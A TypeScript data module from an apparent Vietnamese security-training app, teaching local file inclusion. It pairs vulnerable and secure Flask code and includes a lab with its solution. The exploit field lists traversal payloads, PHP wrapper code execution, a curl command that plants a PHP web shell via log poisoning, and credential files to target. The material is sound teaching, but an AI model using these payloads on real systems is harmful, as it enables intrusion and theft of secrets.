import { VulnModule } from "../vulnerabilities";

export const lfi: VulnModule = {
  id: "lfi",
  title: "File Inclusion (LFI/RFI)",
  icon: "Folder",
  category: "Path Traversal",
  severity: "High",
  owaspRef: "A01:2021 - Broken Access Control",
  description:
    "File Inclusion cho phép attacker đọc (LFI) hoặc include file từ remote server (RFI). Local File Inclusion đặc biệt nguy hiểm khi kết hợp với các kỹ thuật như log poisoning.",
  howItWorks: `Khi ứng dụng load file dựa trên user input:

# Vulnerable code
page = request.args.get('page')
return open(f'templates/{page}').read()

# Normal request
http://target.com/view?page=about.html

# LFI attack (path traversal)
http://target.com/view?page=../../../etc/passwd

Attacker sử dụng ../ để thoát khỏi thư mục hiện tại và đọc file hệ thống.`,
  impact: [
    "Đọc file nhạy cảm: /etc/passwd, /etc/shadow, config files",
    "Đọc source code ứng dụng",
    "Remote Code Execution (qua log poisoning, PHP wrappers)",
    "Truy cập SSH keys, database credentials",
    "Thông tin thu thập cho tấn công sâu hơn",
  ],
  prevention: [
    "Whitelist các file được phép truy cập",
    "Sử dụng IDs/mapping thay vì filenames trực tiếp",
    "Chroot/sandboxing",
    "Loại bỏ ../ và ký tự đặc biệt",
    "Restrict file permissions",
  ],
  examples: [
    {
      title: "Page Viewer - LFI",
      vulnerableCode: `@app.route('/view')
def view_page():
    page = request.args.get('page', 'home.html')
    # ❌ VULNERABLE: Path traversal
    filepath = f'templates/pages/{page}'
    try:
        with open(filepath, 'r') as f:
            content = f.read()
        return content
    except FileNotFoundError:
        return 'Page not found', 404`,
      secureCode: `import os

ALLOWED_PAGES = {'home.html', 'about.html', 'contact.html'}

@app.route('/view')
def view_page():
    page = request.args.get('page', 'home.html')
    
    # ✅ Whitelist check
    if page not in ALLOWED_PAGES:
        return 'Page not found', 404
    
    # ✅ Resolve path và verify nó nằm trong thư mục cho phép
    base_dir = os.path.realpath('templates/pages')
    filepath = os.path.realpath(os.path.join(base_dir, page))
    
    if not filepath.startswith(base_dir):
        return 'Access denied', 403
    
    with open(filepath, 'r') as f:
        return f.read()`,
      explanation:
        "Whitelist + realpath check đảm bảo chỉ các file cho phép và nằm trong thư mục an toàn mới được truy cập.",
      exploitExample: `# Basic LFI - Path Traversal
?page=../../../etc/passwd
?page=....//....//....//etc/passwd
?page=..%2f..%2f..%2fetc%2fpasswd

# Đọc source code
?page=../app.py
?page=../../../var/www/html/config.php

# Null byte (PHP < 5.3)
?page=../../../etc/passwd%00

# PHP Wrappers (nếu dùng PHP)
?page=php://filter/convert.base64-encode/resource=config.php
?page=php://input  (POST: <?php system('id'); ?>)
?page=data://text/plain,<?php system('id'); ?>

# Log Poisoning (LFI → RCE)
# 1. Inject code vào log file qua User-Agent
curl -A "<?php system(\\$_GET['cmd']); ?>" http://target.com/
# 2. Include log file
?page=../../../var/log/apache2/access.log&cmd=id

# Linux interesting files
/etc/passwd
/etc/shadow
/etc/hosts
/proc/self/environ
/var/log/auth.log
/home/user/.ssh/id_rsa
/home/user/.bash_history`,
    },
  ],
  relatedTools: ["Burp Suite", "Gobuster", "LFISuite", "wfuzz"],
  labs: [
    {
      id: "lfi-lab-1",
      title: "LFI Lab 1: Basic LFI - Read System Files",
      difficulty: "Beginner",
      category: "File Inclusion",
      description: "Khai thác page viewer để đọc /etc/passwd.",
      objective: "Đọc nội dung file /etc/passwd thông qua LFI.",
      hints: [
        "Quan sát URL parameter khi navigate giữa các trang",
        "Thử thay đổi filename thành path traversal",
        "Sử dụng ../ để đi lên thư mục cha",
      ],
      solution: `URL: http://target.com/view?page=../../../etc/passwd

Nếu bị filter, thử:
?page=....//....//....//etc/passwd
?page=..%2f..%2f..%2fetc%2fpasswd`,
      tools: ["Browser", "Burp Suite"],
      steps: [
        "Xem URL khi chuyển trang: ?page=about.html",
        "Thử ?page=../../../etc/passwd",
        "Nếu bị chặn, thử encoding hoặc double traversal",
        "Đọc thêm: /etc/hosts, /proc/version",
      ],
    },
  ],
  references: [
    {
      title: "OWASP Path Traversal",
      url: "https://owasp.org/www-community/attacks/Path_Traversal",
    },
    {
      title: "HackTricks - File Inclusion",
      url: "https://book.hacktricks.xyz/pentesting-web/file-inclusion",
    },
  ],
};
